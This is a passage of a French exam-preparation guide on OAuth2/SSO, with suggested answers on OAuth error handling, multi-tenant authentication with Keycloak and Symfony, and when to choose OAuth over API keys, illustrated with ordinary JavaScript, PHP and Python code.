**6. `temporarily_unavailable`**

- Cause : Le serveur est en maintenance
- Solution : Réessayer après un délai

**Gestion globale des erreurs :**

```javascript
// src/auth/errorHandler.js
export function handleOAuthError(error, errorDescription) {
    const errors = {
        access_denied: {
            title: 'Autorisation refusée',
            message: 'Vous avez refusé l\'accès à l\'application.',
            action: 'retry'
        },
        invalid_request: {
            title: 'Erreur de configuration',
            message: 'Une erreur technique est survenue.',
            action: 'contact_support'
        },
        server_error: {
            title: 'Erreur serveur',
            message: 'Le serveur d\'authentification rencontre un problème.',
            action: 'retry_later'
        }
    };

    const errorInfo = errors[error] || {
        title: 'Erreur d\'authentification',
        message: errorDescription || 'Une erreur est survenue.',
        action: 'contact_support'
    };

    // Logger pour debugging
    console.error('OAuth Error:', {
        error,
        description: errorDescription,
        timestamp: new Date().toISOString()
    });

    // Envoyer à un service de monitoring (Sentry, etc.)
    if (window.Sentry) {
        window.Sentry.captureException(new Error(
            `OAuth Error: ${error} - ${errorDescription}`
        ));
    }

    return errorInfo;
}
```

**Gestion des erreurs de token :**

```javascript
// src/api/apiClient.js
async function callApi(endpoint) {
    try {
        const token = await getAccessToken();

        const response = await fetch(endpoint, {
            headers: {
                'Authorization': `Bearer ${token}`
            }
        });

        if (response.status === 401) {
            // Token expiré ou invalide
            try {
                // Tenter un refresh
                await refreshToken();
                // Réessayer la requête
                return callApi(endpoint);
            } catch (refreshError) {
                // Refresh impossible, déconnecter
                await logout();
                window.location.href = '/login';
            }
        }

        if (response.status === 403) {
            // Token valide mais permissions insuffisantes
            throw new PermissionError('Accès refusé');
        }

        return response.json();
    } catch (error) {
        throw error;
    }
}
```

**Bonnes pratiques :**

1. Logger toutes les erreurs OAuth pour investigation
2. Ne jamais exposer de détails techniques à l'utilisateur
3. Prévoir un fallback pour chaque type d'erreur
4. Monitorer les erreurs (Sentry, DataDog)
5. Tester les scénarios d'erreur (refus, timeout, etc.)

---

### Question 14 : Architecture multi-tenant

**Q : Comment gérer l'authentification dans une application multi-tenant avec OAuth/OIDC ?**

**Réponse suggérée :**

Dans une application **multi-tenant** (SaaS B2B), plusieurs organisations (tenants) partagent la même infrastructure
mais ont des données et utilisateurs isolés.

**Stratégies d'authentification multi-tenant :**

**Approche 1 : Un realm Keycloak par tenant**

```
Keycloak
├── Realm: tenant-acme
│   ├── Users: alice@acme.com, bob@acme.com
│   └── Client: app-acme
├── Realm: tenant-techcorp
│   ├── Users: charlie@techcorp.com
│   └── Client: app-techcorp
```

Avantages :

- Isolation complète
- Configuration personnalisée par tenant (MFA, branding)

Inconvénients :

- Complexité de gestion
- Duplication de configuration

**Approche 2 : Un seul realm, identification par domaine**

```
Keycloak - Realm: mon-app
├── Users
│   ├── alice@acme.com → tenant_id: 1
│   ├── bob@acme.com → tenant_id: 1
│   └── charlie@techcorp.com → tenant_id: 2
```

Le tenant est identifié par :

- Le domaine email
- Un attribut custom dans le token
- Le subdomain de connexion

**Identification du tenant :**

**Option A : Subdomain**

```
https://acme.monapp.com → tenant: acme
https://techcorp.monapp.com → tenant: techcorp
```

```javascript
// React : détection du tenant
function getTenantFromUrl() {
    const hostname = window.location.hostname;
    const subdomain = hostname.split('.')[0];

    if (subdomain === 'www' || subdomain === 'monapp') {
        throw new Error('Tenant subdomain required');
    }

    return subdomain;
}

// Configuration OAuth dynamique
const tenant = getTenantFromUrl();

const authConfig = {
    authority: `https://auth.monapp.com/realms/${tenant}`,
    client_id: `app-${tenant}`,
    // ...
};
```

**Option B : Claim dans le token**

```json
{
  "sub": "user-123",
  "email": "alice@acme.com",
  "tenant_id": "acme",
  "tenant_name": "Acme Corporation",
  "roles": [
    "admin"
  ]
}
```

```php
// Symfony : extraction du tenant depuis le token
#[Route('/api/data')]
public function getData(Request $request): JsonResponse
{
    $token = $this->getTokenFromRequest($request);
    $payload = $this->jwtValidator->validate($token);
    
    $tenantId = $payload->tenant_id ?? null;
    
    if (!$tenantId) {
        throw new AccessDeniedException('No tenant in token');
    }
    
    // Filtrer les données par tenant
    $data = $this->dataRepository->findByTenant($tenantId);
    
    return $this->json($data);
}
```

**Option C : Header personnalisé**

```javascript
// React : envoi du tenant dans chaque requête
fetch('/api/data', {
    headers: {
        'Authorization': `Bearer ${token}`,
        'X-Tenant-ID': tenant
    }
});
```

```php
// Symfony : vérification de cohérence
$tenantFromHeader = $request->headers->get('X-Tenant-ID');
$tenantFromToken = $payload->tenant_id;

if ($tenantFromHeader !== $tenantFromToken) {
    throw new BadRequestException('Tenant mismatch');
}
```

**SSO multi-tenant :**

Un utilisateur pourrait appartenir à plusieurs tenants (consultant travaillant pour plusieurs clients).

```json
{
  "sub": "user-456",
  "email": "consultant@freelance.com",
  "tenants": [
    {
      "id": "acme",
      "name": "Acme Corp",
      "roles": [
        "consultant"
      ]
    },
    {
      "id": "techcorp",
      "name": "Tech Corp",
      "roles": [
        "admin"
      ]
    }
  ]
}
```

```javascript
// React : sélection du tenant
function TenantSelector({tenants, onSelectTenant}) {
    return (
        <div>
            <h2>Sélectionnez une organisation</h2>
            {tenants.map(tenant => (
                <button
                    key={tenant.id}
                    onClick={() => onSelectTenant(tenant.id)}
                >
                    {tenant.name}
                </button>
            ))}
        </div>
    );
}
```

**Sécurité multi-tenant :**

> **Principe fondamental :** Ne JAMAIS faire confiance au tenant fourni par le client. Toujours le valider côté serveur.

```php
// Doctrine Filter pour isolation des données
// src/Doctrine/Filter/TenantFilter.php
class TenantFilter extends SQLFilter
{
    public function addFilterConstraint(
        ClassMetadata $targetEntity,
        $targetTableAlias
    ): string {
        if (!$targetEntity->hasField('tenantId')) {
            return '';
        }
        
        $tenantId = $this->getParameter('tenant_id');
        
        return sprintf(
            '%s.tenant_id = %s',
            $targetTableAlias,
            $tenantId
        );
    }
}

// Activation du filtre
$filter = $entityManager->getFilters()->enable('tenant_filter');
$filter->setParameter('tenant_id', $user->getTenantId());
```

---

### Question 15 : OAuth vs API Keys

**Q : Quand utiliser OAuth 2.0 vs de simples API Keys ? Quels sont les avantages et inconvénients ?**

**Réponse suggérée :**

**API Keys** et **OAuth 2.0** résolvent des problématiques différentes.

**API Keys :**

```bash
# Exemple d'utilisation
curl -H "X-API-Key: sk_live_abc123xyz" https://api.example.com/data
```

**Caractéristiques :**

- Clé statique, longue durée de vie
- Identifie l'application, pas l'utilisateur
- Permissions all-or-nothing (la clé a tous les droits ou aucun)
- Simple à implémenter

**Avantages :**

- Simplicité extrême
- Pas de redirection utilisateur
- Idéal pour machine-to-machine

**Inconvénients :**

- Pas de granularité des permissions
- Si compromise, donne accès complet
- Pas d'expiration automatique
- Difficile de révoquer pour un cas spécifique

**OAuth 2.0 :**

**Caractéristiques :**

- Tokens temporaires, courte durée
- Identifie l'utilisateur ET l'application
- Permissions granulaires (scopes)
- Nécessite une infrastructure OAuth

**Avantages :**

- Sécurité renforcée (expiration, rotation)
- Délégation de permissions (app tierce)
- Révocation granulaire
- Standard de l'industrie

**Inconvénients :**

- Complexité d'implémentation
- Nécessite un Authorization Server
- Flow de redirection peut perturber UX

**Comparaison par cas d'usage :**

| Cas d'usage                                    | Solution                              | Raison                                |
|------------------------------------------------|---------------------------------------|---------------------------------------|
| Accès à votre propre API depuis votre frontend | **OAuth 2.0**                         | Besoin d'identifier l'utilisateur     |
| Script de backup automatique                   | **API Key**                           | Pas d'utilisateur, accès machine      |
| App mobile d'un client                         | **OAuth 2.0**                         | Permissions par utilisateur           |
| Webhook de notification                        | **API Key** ou **Client Credentials** | Machine-to-machine                    |
| Intégration tierce (Zapier, IFTTT)             | **OAuth 2.0**                         | Délégation de permissions utilisateur |
| CLI interne développeur                        | **API Key**                           | Simplicité                            |

**Exemple de transition API Key → OAuth :**

Vous avez une API interne avec API Keys. Vous voulez maintenant permettre à des apps tierces d'y accéder.

**Avant (API Key) :**

```python
# Script Python
import requests

API_KEY = "sk_abc123"

response = requests.get(
    "https://api.monapp.com/users",
    headers={"X-API-Key": API_KEY}
)
```

Problème : L'API Key donne accès à TOUS les utilisateurs. Pas de granularité.

**Après (OAuth 2.0) :**

```python
import requests
from requests_oauthlib import OAuth2Session

# Configuration OAuth
client_id = "my-cli-app"
client_secret = "secret"
token_url = "https://auth.monapp.com/token"

# Obtenir un token
auth = (client_id, client_secret)
data = {"grant_type": "client_credentials"}

token_response = requests.post(token_url, auth=auth, data=data)
access_token = token_response.json()["access_token"]

# Utiliser le token
response = requests.get(
    "https://api.monapp.com/users",
    headers={"Authorization": f"Bearer {access_token}"}
)
```

Avantages :

- Le token expire (15 minutes)
- On peut limiter les scopes (`read:users` mais pas `write:users`)
- On peut révoquer l'accès sans changer toutes les clés

**Recommandation finale :**

- **API Keys** : Projets simples, usage interne, machine-to-machine
- **OAuth 2.0** : Apps avec utilisateurs, intégrations tierces, besoins de sécurité élevés

Un bon compromis : Supporter les deux. API Keys pour la simplicité, OAuth pour la sécurité.

```php
// Symfony : Support des deux méthodes
public function authenticate(Request $request): bool
{
    // Vérifier si Authorization header avec Bearer token
    $authHeader = $request->headers->get('Authorization');
    if ($authHeader && str_starts_with($authHeader, 'Bearer ')) {
        return $this->validateOAuthToken($authHeader);
    }
    
    // Sinon, vérifier l'API Key
    $apiKey = $request->headers->get('X-API-Key');
    if ($apiKey) {
        return $this->validateApiKey($apiKey);
    }
    
    return false;
}
```

---

Voilà les 15 questions techniques couvrant tous les aspects du module OAuth2/SSO. Ces questions sont représentatives de
ce qui pourrait être demandé à l'examen CDA. L'important est de comprendre les concepts, pas de mémoriser par cœur, et
de pouvoir expliquer avec des exemples concrets.